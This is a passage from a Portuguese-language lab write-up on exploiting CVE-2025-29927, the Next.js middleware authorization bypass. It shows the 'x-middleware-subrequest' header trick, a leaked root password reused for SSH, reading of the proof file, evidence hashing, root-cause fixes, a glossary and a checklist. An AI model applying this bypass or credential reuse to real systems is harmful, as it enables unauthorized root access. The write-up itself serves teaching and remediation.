| `stat -c "formato" arquivo` | Lê metadados e controla o formato | Confirma tipo, dono, tamanho e caminho antes da leitura |
| `%A %U:%G %s %n` | Mostra permissões, dono, grupo, bytes e nome | Registra as características relevantes da prova |
| `;` | Separa comandos remotos sequenciais | Só depois da inspeção ocorre a leitura |
| `printf "proof: "` | Adiciona um rótulo sem quebra de linha | Associa claramente o valor ao arquivo |
| `cat /root/proof.txt` | Lê o arquivo descoberto anteriormente | Obtém a prova final |
| Aspas simples externas | Mantêm os três comandos no lado remoto | Evitam executar `stat`/`cat` na máquina atacante |
| `| tee arquivo` | Salva localmente stdout retornado pelo SSH | Preserva a prova exata |

### Saída obtida

```text
-r-------- root:root 33 bytes /root/proof.txt
proof: 428b2e39510ef1028d695a51e1958680
```

### Resultado

O arquivo era legível apenas por `root`, coerente com `-r--------`, e a sessão autenticada tinha `uid=0`. A prova final foi obtida sem alterar o arquivo.

## Fase 9 — Registrar a integridade das evidências

Depois de concluir a coleta, os arquivos locais receberam hashes. Isso não prova por si só a origem do dado, mas permite detectar alteração posterior em relação a esta lista.

**Objetivo:** usar `sha256sum` para calcular um resumo criptográfico de cada evidência e salvar a lista localmente.

```bash
sha256sum /root/lab-cve-2025-29927/evidence/* | tee /root/lab-cve-2025-29927/evidence/SHA256SUMS
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `sha256sum` | Calcula um hash SHA-256 por arquivo | Registra uma referência de integridade |
| `*` | Curinga expandido pelo shell local para os arquivos existentes | Inclui todas as evidências presentes antes da criação de `SHA256SUMS` |
| `| tee SHA256SUMS` | Mostra a lista e a grava em um novo arquivo | Mantém o manifesto junto das evidências |

### Saída obtida

```text
58d73ba5505db8de8abb0c114e40a52e8b56a9ecfec8864f64c4c3034f4912c0  /root/lab-cve-2025-29927/evidence/curl-admin-baseline.txt
fcc84d3f951bbab4cb7e2b14a4674f45f2195e994a567a271c03bb59f3707f00  /root/lab-cve-2025-29927/evidence/curl-admin-middleware.txt
8dc00cd4625d0ef522d70706c5d91a3036fd3ca2168caf9463a7b01612a809f2  /root/lab-cve-2025-29927/evidence/proof.txt
dc2b06857cc38349dbefd2a3c8ff978a06af37698bc06e5262a546f8b54562d6  /root/lab-cve-2025-29927/evidence/ssh-validation.txt
```

(saída truncada — a real é maior; o manifesto `SHA256SUMS` contém os hashes de todos os arquivos que existiam quando o curinga foi expandido.)

## Causa-raiz e correção

| Problema explorado | Causa-raiz | Efeito observado | Correção recomendada |
|---|---|---|---|
| Bypass de autorização no Next.js | Confiança em `x-middleware-subrequest`, um marcador interno controlável externamente, combinada com autorização somente no middleware | `/admin` mudou de `307` para `200` | Atualizar para uma versão corrigida indicada no [advisory oficial](https://github.com/vercel/next.js/security/advisories/GHSA-f82v-jwr5-mffw); bloquear/remover o cabeçalho na borda enquanto não for possível atualizar; repetir autorização perto do recurso |
| Exposição de credencial | Segredo de sistema inserido diretamente no HTML de uma rota administrativa | Usuário e senha apareceram no corpo HTTP | Nunca renderizar credenciais; usar gerenciador de segredos e rotacionar imediatamente qualquer segredo exposto |
| Reutilização de senha no SSH | A credencial exposta era válida para login direto de `root` | Acesso imediato como `uid=0` | Desabilitar `PermitRootLogin` por senha, preferir chaves, aplicar MFA/bastion quando cabível e usar credenciais exclusivas |
| Autorização em camada única | A página confiava que o middleware sempre seria executado | O destino entregou o conteúdo sem segunda checagem | Aplicar defesa em profundidade e validar a autorização no handler/serviço que acessa o dado |

## Troubleshooting

### O valor simples não funciona

Neste alvo, `x-middleware-subrequest: middleware` funcionou. A forma com cinco repetições também retornou `200`. Em outro ambiente, o valor depende da organização/versão, e um proxy pode remover o cabeçalho. A técnica correta de validação continua sendo comparar status, `Location`, tamanho e conteúdo com um baseline, sem confundir um `200` genérico com acesso real.

### `/api/secret` retorna `404`

Foi uma tentativa real que falhou. O teste sem cabeçalho também produziu `404`, portanto o problema não foi uma variante incorreta do bypass. O frontend anunciava uma rota que não estava implementada/acessível nessa implantação. As rotas `/admin`, `/dashboard` e `/profile` comprovaram o vetor bem-sucedido.

### SSH recusa a senha

Verifique primeiro se a resposta administrativa foi realmente `200` e copie o segredo sem HTML ou espaços. Em um alvo corrigido, a senha pode ter sido rotacionada. Neste lab, a autenticação funcionou e retornou `uid=0(root)`; não foi necessário tentar nomes alternativos ou força bruta.

## Limpeza e impacto

Nenhum arquivo foi criado, alterado ou removido no alvo. As ações remotas foram de leitura: identidade, hostname, diretório, kernel, busca limitada e leitura da prova. Localmente, foram criadas evidências em `/root/lab-cve-2025-29927/evidence/` e a chave ED25519 do alvo foi acrescentada ao arquivo local de hosts conhecidos pelo cliente SSH.

O impacto demonstrado é crítico: uma requisição HTTP sem autenticação levou à exposição de credencial e, pela reutilização no SSH, ao comprometimento direto de `root`.

## Cadeia de exploração

```text
192.168.134.215
  ├── 22/tcp   OpenSSH 9.6p1 Ubuntu
  └── 3000/tcp Next.js
          |
          ├── GET /admin
          |     └── 307 -> /unauthorized
          |
          └── GET /admin + x-middleware-subrequest: middleware
                └── 200 -> root:modeling-katja-lad-common
                              |
                              └── SSH root@192.168.134.215
                                    └── uid=0(root)
                                          └── /root/proof.txt
                                                └── 428b2e39510ef1028d695a51e1958680
```

## Glossário

| Termo | Significado neste documento |
|---|---|
| API | Interface de programação; aqui, uma rota sob `/api/` anunciada pelo frontend |
| Auth bypass | Contorno de uma verificação de autenticação/autorização |
| Autorização | Decisão sobre o que uma identidade pode acessar |
| Baseline | Resposta normal usada como controle para comparar um teste |
| CVE | Identificador público padronizado de uma vulnerabilidade conhecida |
| ECDSA | Algoritmo de assinatura usado por uma das chaves de host do SSH |
| ED25519 | Algoritmo moderno usado pela chave de host registrada pelo SSH |
| Endpoint | Caminho de aplicação que recebe uma requisição, como `/admin` |
| Fingerprint | Característica observável usada para identificar tecnologia ou versão |
| Frontend | Parte da aplicação entregue ao navegador; aqui, o HTML com links |
| Handler | Código que atende uma rota e produz a resposta |
| HTTP | Protocolo usado entre `curl` e a aplicação na porta 3000 |
| ICMP | Protocolo usado pelo `ping` para testar alcance |
| Middleware | Código intermediário executado antes do handler/página |
| Next.js | Framework web baseado em React identificado no cabeçalho HTTP |
| NSE | Motor de scripts do Nmap, acionado por `-sC` |
| Payload | Dado/comando preparado para provocar um comportamento; aqui, cabeçalho HTTP ou string transportada pelo SSH |
| Proxy | Componente intermediário capaz de filtrar cabeçalhos antes do Next.js |
| React | Biblioteca de interface sobre a qual o Next.js é construído |
| SSH | Protocolo de acesso remoto criptografado exposto na porta 22 |
| TCP | Protocolo de transporte enumerado pelo Nmap |
| TTL | Campo de limite de saltos visto na resposta do `ping` |
| UID | Identificador numérico de usuário; zero representa `root` em Unix/Linux |
| VPN | Rede privada virtual normalmente usada para alcançar o lab; a rota já estava funcional nesta sessão |

## Checklist final

- [x] Confirmar alcance sem concluir sistema operacional apenas pelo TTL.
- [x] Enumerar todas as portas antes de sondar versões.
- [x] Tratar o nome inicial do serviço por porta como hipótese, não verdade.
- [x] Ler cabeçalhos HTTP como `X-Powered-By`, `Location` e status.
- [x] Descobrir rotas a partir da aplicação antes de inventar caminhos.
- [x] Criar baseline sem payload.
- [x] Mudar somente o cabeçalho no teste discriminante.
- [x] Exigir mudança de conteúdo, e não apenas um status `200`.
- [x] Investigar respostas divergentes, como o `404` da API.
- [x] Correlacionar credenciais expostas com serviços já enumerados.
- [x] Distinguir shell local, transporte SSH e shell remoto.
- [x] Usar `find` antes de ler uma flag/prova.
- [x] Evitar alterações desnecessárias no alvo.
- [x] Recomendar patch, filtragem do cabeçalho, defesa em profundidade e rotação de segredos.

## Auditoria do documento

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | ✅ | Campos obrigatórios presentes |
| A | A2 Índice | ✅ | Links para todas as fases principais |
| A | A3 Pré-requisitos | ✅ | Ferramentas, alvo e contexto listados antes da Fase 1 |
| A | A4 Como pensar | ✅ | Fluxo completo antes dos comandos |
| A | A5 Glossário | ✅ | Termos técnicos definidos |
| A | A6 Checklist | ✅ | Lista de observações reutilizáveis presente |
| A | A7 Causa-raiz/correção | ✅ | Quatro problemas mapeados |
| B | B1 Decisões sem suporte | ✅ | Cada transição parte de comando e saída anteriores |
| B | B2 Variáveis no corpo | ✅ | Variáveis aparecem apenas no laço realmente executado e são explicadas |
| B | B3 Truncamento | ✅ | Cada output reduzido está marcado explicitamente |
| B | B4 Tabelas de parâmetros | ✅ | Todos os comandos novos possuem tabela |
| B | B5 Caminhos sem descoberta | ✅ | `find` revelou `/root/proof.txt` antes de `stat`/`cat` |
| B | B6 Scripts externos | ✅ | Nenhum script externo foi usado |
| B | B7 Comandos sensíveis | ✅ | Avisos inline antes de cada uso documentado de senha |
| B | B8 Fontes | ✅ | Links completos do advisory e ficha técnica incluídos |
| B | B9 Operadores | ✅ | Pipes, redirecionamentos, laço, expansões, escapes e curingas explicados |
| B | B10 Payload remoto | ✅ | Transporte completo e rótulo de execução remota presentes |
| B | B11 Callbacks | ✅ | Não houve callback/exfiltração fora da resposta direta |
| B | B12 Artefatos | ✅ | Nenhum payload customizado foi criado; evidências locais têm caminho declarado |
| B | B13 Vetor final | ✅ | `404` falho e bypass bem-sucedido estão diferenciados |
| B | B14 Valores ambientais | ✅ | IP tem origem no enunciado; portas e hostname vieram de saídas anteriores |
| C | C1/C2 Glossário | ✅ | Acrônimos e termos usados foram cruzados |
| D | D1 Linearidade | ✅ | Resultados aparecem antes do uso |
| D | D2 Flag/prova | ✅ | Descoberta por `find` precede leitura |
| D | D3 Transporte | ✅ | SSH completo precede interpretação de stdout remoto |
| E | E1 Objetivo das ferramentas | ✅ | Primeira aparição de cada ferramenta tem linha `Objetivo:` |
| E | E2 Pré-requisitos versus corpo | ✅ | Ferramentas usadas e listadas foram cruzadas |
| F | F1 Leitor frio | ✅ | Máquina, diretório, interpretador, saída e divergências são explicitados |
| F | F2 Reprodução sequencial | ✅ | Nenhum resultado futuro é pressuposto |
| F | F3 Pensamento ofensivo | ✅ | Observação, pergunta, hipótese, teste, resultado e decisão narrados |
| F | F4 Comandos explicados | ✅ | Flags, operadores, camadas e efeitos possuem explicação |
